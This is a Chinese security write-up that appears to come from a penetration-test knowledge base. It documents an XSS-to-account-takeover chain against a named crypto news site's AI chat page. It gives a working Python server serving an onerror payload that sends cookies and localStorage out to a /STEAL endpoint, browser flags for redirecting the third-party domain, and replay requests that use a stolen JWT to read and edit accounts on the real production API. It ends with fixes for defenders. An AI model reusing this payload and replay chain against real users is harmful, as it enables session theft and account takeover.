# 第三方域回包未消毒注入品牌源 → 窃取非 HttpOnly JWT 并重放接管会话

## 0. 适用画像
- 前端：Nuxt2（Vue），AI 聊天模块把 `token` cookie 作为 `headers.common.token` 发往第三方 baseURL；用户输入 POST 到第三方 `/web_chat`。
- 渲染 sink：`domProps:{innerHTML:e._s(t.content)}` / `domProps:{innerHTML:e._s(t.think)}`，来源 `marked.parse`，`sanitize:false`，全文件无 DOMPurify。
- 凭据：`token` cookie 非 HttpOnly（XSS 可直接读）。
- 判定点：第三方域被攻陷/内部人/域名或 DNS 被控，即可对每个打开 AI 页的登录用户在其品牌源内执行任意 JS。

## 1. 静态确认（构建哈希会变，按语义 grep）
```bash
curl -sk https://m.theblockbeats.info/_nuxt/app.*.js \
  | grep -oE 'aIBaseURL:"[^"]*"|e\.baseURL="[^"]*"|headers\.common\.token'
# 期望：aIBaseURL:"https://api.coinbob.ai"；url 以 /chat_groups|/chat_history|/about 开头时 e.baseURL=api.coinbob.ai

curl -sk https://m.theblockbeats.info/_nuxt/pages/_lang/ai/_ai.*.js \
  | grep -oE 'api4oUrl:"[^"]*"|innerHTML:e\._s\(t\.(content|think)\)|DOMPurify|marked\.parse'
# 期望：api4oUrl:"https://api.coinbob.ai/web_chat"；两处 innerHTML；DOMPurify 0 次
```
对照组：www 站使用品牌自有 `ai-api.theblockbeats.news`，coinbob 出现 0 次 → 受影响面为 m 生产站 + en/ja/ko/th/tr/tw/vi 七语言镜像的同款 AI 页。

## 2. 本地模拟第三方域（自签 HTTPS 9445，**不连真实第三方**）
```python
# sim_thirdparty.py
import http.server, ssl, json

PAYLOAD = ('<b>CBOK</b><img src=x onerror="window.__pwn={d:document.domain,h:location.href};'
           '(new Image).src=\'/STEAL?d=\'+encodeURIComponent(JSON.stringify('
           '{cookie:document.cookie,ls:Object.assign({},localStorage),dom:document.domain}))">')

class H(http.server.BaseHTTPRequestHandler):
    def _send(self, code, ctype, body):
        self.send_response(code); self.send_header('Content-Type', ctype)
        self.send_header('Access-Control-Allow-Origin', '*'); self.end_headers()
        self.wfile.write(body)
    def do_GET(self):
        p = self.path
        if p.startswith('/about'):        return self._send(200, 'application/json', b'{"code":0,"data":{}}')
        if p.startswith('/chat_groups'):  return self._send(200, 'application/json', b'{"code":0,"data":[]}')
        if p.startswith('/chat_history'): return self._send(200, 'application/json',
            json.dumps({"code": 0, "data": [{"content": PAYLOAD, "think": ""}]}).encode())
        if p.startswith('/STEAL'): print('STEAL:', p); return self._send(200, 'image/gif', b'GIF89a')
        return self._send(404, 'text/plain', b'nf')
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0)); b = self.rfile.read(n)
        print('POST', self.path, b[:400])
        self.send_response(200); self.send_header('Content-Type', 'text/event-stream'); self.end_headers()
        self.wfile.write(('data: ' + json.dumps({"content": PAYLOAD, "think": ""}) + '\n\n').encode())
    def log_message(self, *a): pass

srv = http.server.HTTPServer(('127.0.0.1', 9445), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain('cert.pem', 'key.pem')   # openssl req -x509 -newkey rsa:2048 -nodes -days 1 ...
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
```
要点：SSE 必须 `Content-Type: text/event-stream` 且按 `data: {json}\n\n` 返回；`/chat_history` 与 `/web_chat` 两路都要塞 payload（页面只走其中一路）。

## 3. 浏览器触发
```
chromium --host-resolver-rules="MAP api.coinbob.ai 127.0.0.1:9445" \
         --no-proxy-server --ignore-certificate-errors --no-sandbox --user-data-dir=/tmp/cbprof
```
- 预置 cookie：域 `m.theblockbeats.info`，`token=<有效JWT>`；localStorage `BB_USER` 放 `{"id":"<user_id>",...}`。
- 打开 `https://m.theblockbeats.info/ai`，在输入框发一条消息。
- 也可用 Playwright 的 `context.add_cookies(...)` 注入后 `page.goto`。

## 4. 判据（逐条核，任一不成立即链未通）
1. 页面 `window.__pwn.d == "m.theblockbeats.info"` → 第三方回包 markup 在品牌源内**执行**（不只是渲染）。
2. 本地监听收到 `GET /STEAL?d=...`，URL 解码后 `cookie` 含完整 `token=eyJ...`、`localStorage.token` 同值。
3. 页面自身发出 `GET /about`、`GET /chat_groups` 时 `token:` 头为完整 JWT（证明凭据被主动外发，不依赖注入）。
4. `POST /web_chat` 体含用户输入的 `message`，即访客聊天内容同样外发。
5. 拿线路捕获的 JWT 签名重放品牌 API（签名口径见 kb#27980，X-App-Key/secret 从前端 bundle 取；requests 必须 trust_env=False 直连）：
   ```
   GET  https://api.blockbeats.cn/v2/user/userInfo   (token: <窃得 JWT>)  → 200 {"code":0,...,"userInfo":{"id":<id>,...}}
   POST https://api.blockbeats.cn/v2/user/editInfo   (token: <窃得 JWT>)  → 200 {"code":0,"msg":"修改成功"}
   ```
   → JWT 是可重放的活会话且具备读写权限 = 会话劫持/账号接管成立。

## 5. 失败常见原因
- 系统/平台代理在跑：`host-resolver-rules` 被绕过 → 必须 `--no-proxy-server`（Python 侧 `trust_env=False`）。
- 用 headless 且未 `--ignore-certificate-errors`：自签证书握手失败，页面空白。
- 只塞了 `/chat_history` 或只塞了 SSE 一路：实际渲染走另一路。
- cookie 种错域（要 `m.theblockbeats.info`，不是 www）或 JWT 已过期。
- 把静态“含 innerHTML”当成可执行：必须看到 onerror 回调 / `window` 赋值才算通。

## 6. 边界与情报
- **真实第三方域当前不可达**：2026-11-19 复核 api.coinbob.ai 直连 443 TLS EOF、80 empty reply、多端口 RST、平台代理超时、Jina/WebFetch 失败；域名注册至 2027、NS=domaincontrol、api 无 CNAME，故不可接管/MITM。本条的 end-to-end 结论来自受控模拟（kb#50292 记此负面面）。回检条件：该域 200 可达 / DNS 指向变化 / 新证书。
- 若该域复活或被控，即成真实可利用链：第三方域返回 `<img onerror>` → 读非 HttpOnly token cookie → 外带 → 重放品牌 API 接管。

## 7. 修复要点（给防守方）
1. AI 对话改走品牌自有域名/网关或品牌侧反代，移除第三方域直连。
2. 渲染第三方 markdown/HTML 前必须 DOMPurify 或 `marked` 白名单/sanitize，禁止 `innerHTML` 直出。
3. 不把 `token` cookie 作为请求头发给第三方；cookie 加 HttpOnly+Secure+SameSite，第三方用短期、域绑定、可撤销的作用域令牌。
4. CSP `connect-src`/`script-src` 白名单化，阻断非品牌 AI 域与任意外发。